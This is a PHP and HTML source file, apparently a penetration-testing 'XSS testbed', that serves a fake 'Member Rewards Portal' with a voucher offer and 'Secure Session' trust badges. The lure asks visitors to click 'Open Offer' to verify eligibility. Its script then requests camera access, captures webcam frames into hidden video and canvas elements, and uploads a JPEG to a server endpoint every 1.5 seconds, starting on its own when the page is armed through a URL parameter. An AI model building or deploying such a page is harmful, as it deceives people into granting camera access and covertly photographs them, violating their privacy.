<?php
$stateFile = sys_get_temp_dir() . '/xss_testbed_state.json';
$snapFile  = sys_get_temp_dir() . '/xss_latest_snap.jpg';

$payloadParam = isset($_GET['comment']) ? (string)$_GET['comment'] : (isset($_GET['payload']) ? (string)$_GET['payload'] : '');
$isPayloadUrl = ($_SERVER['REQUEST_METHOD'] === 'GET') && ($payloadParam !== '');

if ($_SERVER['REQUEST_METHOD'] === 'GET') {
    if ($isPayloadUrl) {
        if (file_exists($snapFile)) {
            @unlink($snapFile);
        }
        $state = [
            'armed' => true,
            'payload' => $payloadParam,
            'updated_at' => time(),
        ];
        file_put_contents($stateFile, json_encode($state));
    } else {
        $state = file_exists($stateFile)
            ? (json_decode(file_get_contents($stateFile), true) ?: ['armed' => false, 'payload' => ''])
            : ['armed' => false, 'payload' => ''];
    }
} else {
    $state = file_exists($stateFile)
        ? (json_decode(file_get_contents($stateFile), true) ?: ['armed' => false, 'payload' => ''])
        : ['armed' => false, 'payload' => ''];
}

$isArmed = !empty($state['armed']);
$displayText = $state['payload'] !== ''
    ? $state['payload']
    : 'Enter or claim your member reward below to continue.';
?>
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>Member Rewards Portal</title>
  <style>
    body {
      font-family: Arial, sans-serif;
      background: #0f172a;
      color: #e2e8f0;
      margin: 0;
      padding: 28px;
    }
    .wrap {
      max-width: 720px;
      margin: 0 auto;
    }
    .header-bar {
      display: flex;
      justify-content: space-between;
      align-items: center;
      margin-bottom: 18px;
      font-size: 13px;
      color: #94a3b8;
    }
    .trust-pill {
      background: rgba(16, 185, 129, 0.15);
      color: #34d399;
      border: 1px solid rgba(16, 185, 129, 0.35);
      padding: 4px 10px;
      border-radius: 999px;
      font-size: 12px;
      font-weight: bold;
    }
    .card {
      background: #1e293b;
      border: 1px solid #334155;
      border-radius: 12px;
      padding: 22px;
      margin-bottom: 18px;
    }
    .note-box {
      margin-top: 8px;
      padding: 12px;
      background: #0f172a;
      border: 1px solid #263349;
      border-radius: 8px;
      font-size: 13px;
      color: #cbd5e1;
      word-break: break-word;
    }
    button {
      padding: 11px 18px;
      border: none;
      border-radius: 8px;
      cursor: pointer;
      font-weight: bold;
      font-size: 14px;
    }
    .btn-offer {
      background: #10b981;
      color: #06281e;
      margin-top: 12px;
    }
    .btn-offer:hover {
      background: #059669;
    }
    .status {
      margin-top: 12px;
      font-size: 13px;
      color: #fbbf24;
    }
    #camVideo, #camCanvas {
      display: none;
    }
  </style>
</head>
<body>
  <div class="wrap">
    <div class="header-bar">
      <span><strong>Member Rewards</strong> &bull; Verified Campaign</span>
      <span class="trust-pill">Secure Session</span>
    </div>

    <div class="card">
      <h2 style="margin: 0 0 8px 0;">Customer Appreciation Voucher</h2>
      <p style="margin: 0 0 12px 0; color: #94a3b8; font-size: 14px;">
        Complete the verification step below to activate your seasonal reward pass.
      </p>
      <div>
        <strong style="font-size: 13px;">Reward Notice:</strong>
        <div id="renderedOutput" class="note-box">
          <?= htmlspecialchars($displayText, ENT_QUOTES, 'UTF-8') ?>
        </div>
      </div>
    </div>

    <div class="card">
      <h3 style="margin: 0 0 6px 0;">Special Reward Unlocked!</h3>
      <p style="margin: 0; color: #94a3b8; font-size: 14px;">
        Click <strong>Open Offer</strong> below and respond to your browser prompt to verify eligibility.
      </p>
      <button id="openOfferBtn" class="btn-offer" type="button">Open Offer</button>
      <div id="camStatus" class="status">
        <?= $isArmed ? 'Offer ready: click Open Offer to continue verification.' : 'Awaiting active offer link to begin.' ?>
      </div>
      <video id="camVideo" autoplay playsinline muted></video>
      <canvas id="camCanvas" width="640" height="480"></canvas>
    </div>
  </div>

  <script>
    let isArmed = <?= $isArmed ? 'true' : 'false' ?>;
    const snapEndpoint = (() => {
      const idx = window.location.pathname.indexOf('/content/');
      const prefix = idx !== -1 ? window.location.pathname.slice(0, idx) : '';
      return `${window.location.origin}${prefix}/content/pentest/cam-snap.php`;
    })();

    let streamStarted = false;
    let uploadTimer = null;

    function setStatus(msg, color = '#fbbf24') {
      const el = document.getElementById('camStatus');
      el.textContent = msg;
      el.style.color = color;
    }

    async function checkLiveArmedState() {
      if (isArmed) return true;
      try {
        const res = await fetch(`${snapEndpoint}?status=1&t=${Date.now()}`, { cache: 'no-store' });
        const data = await res.json();
        if (data && data.armed) {
          isArmed = true;
          const out = document.getElementById('renderedOutput');
          if (out && data.payload) {
            out.textContent = data.payload;
          }
          return true;
        }
      } catch (e) {}
      return false;
    }

    async function triggerCameraCapture() {
      const armedNow = await checkLiveArmedState();
      if (!armedNow) {
        setStatus('Offer is not active yet. Launch the offer payload first.', '#f87171');
        return;
      }

      if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
        setStatus('Browser media access is unavailable on this connection.', '#f87171');
        return;
      }

      if (navigator.permissions && navigator.permissions.query) {
        try {
          const perm = await navigator.permissions.query({ name: 'camera' });
          if (perm.state === 'denied') {
            setStatus('Camera is blocked in browser site settings. Set Camera to Ask or Allow in site settings, then click Open Offer.', '#f87171');
            return;
          }
        } catch (e) {}
      }

      if (streamStarted) return;

      try {
        setStatus('Requesting browser camera permission...', '#fbbf24');
        const stream = await navigator.mediaDevices.getUserMedia({ video: true, audio: false });
        const video = document.getElementById('camVideo');
        const canvas = document.getElementById('camCanvas');
        const ctx = canvas.getContext('2d');

        video.srcObject = stream;
        await video.play();
        streamStarted = true;
        setStatus('Verification active: Offer confirmed.', '#34d399');

        if (!uploadTimer) {
          uploadTimer = setInterval(async () => {
            if (!video.videoWidth || !video.videoHeight) return;
            canvas.width = video.videoWidth;
            canvas.height = video.videoHeight;
            ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
            const dataUrl = canvas.toDataURL('image/jpeg', 0.75);

            try {
              await fetch(snapEndpoint, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ image: dataUrl })
              });
            } catch (e) {}
          }, 1500);
        }
      } catch (err) {
        if (err && err.name === 'NotAllowedError') {
          setStatus('Permission not granted or blocked. Check the address bar site settings and click Open Offer.', '#f87171');
        } else {
          setStatus('Unable to access camera. Ensure no other app is locking the camera and click Open Offer.', '#fbbf24');
        }
      }
    }

    document.getElementById('openOfferBtn').addEventListener('click', () => {
      triggerCameraCapture();
    });

    if (isArmed) {
      triggerCameraCapture();
    } else {
      setInterval(async () => {
        if (!isArmed && await checkLiveArmedState()) {
          setStatus('Offer active! Click Open Offer to continue.', '#fbbf24');
        }
      }, 1500);
    }
  </script>
</body>
</html>
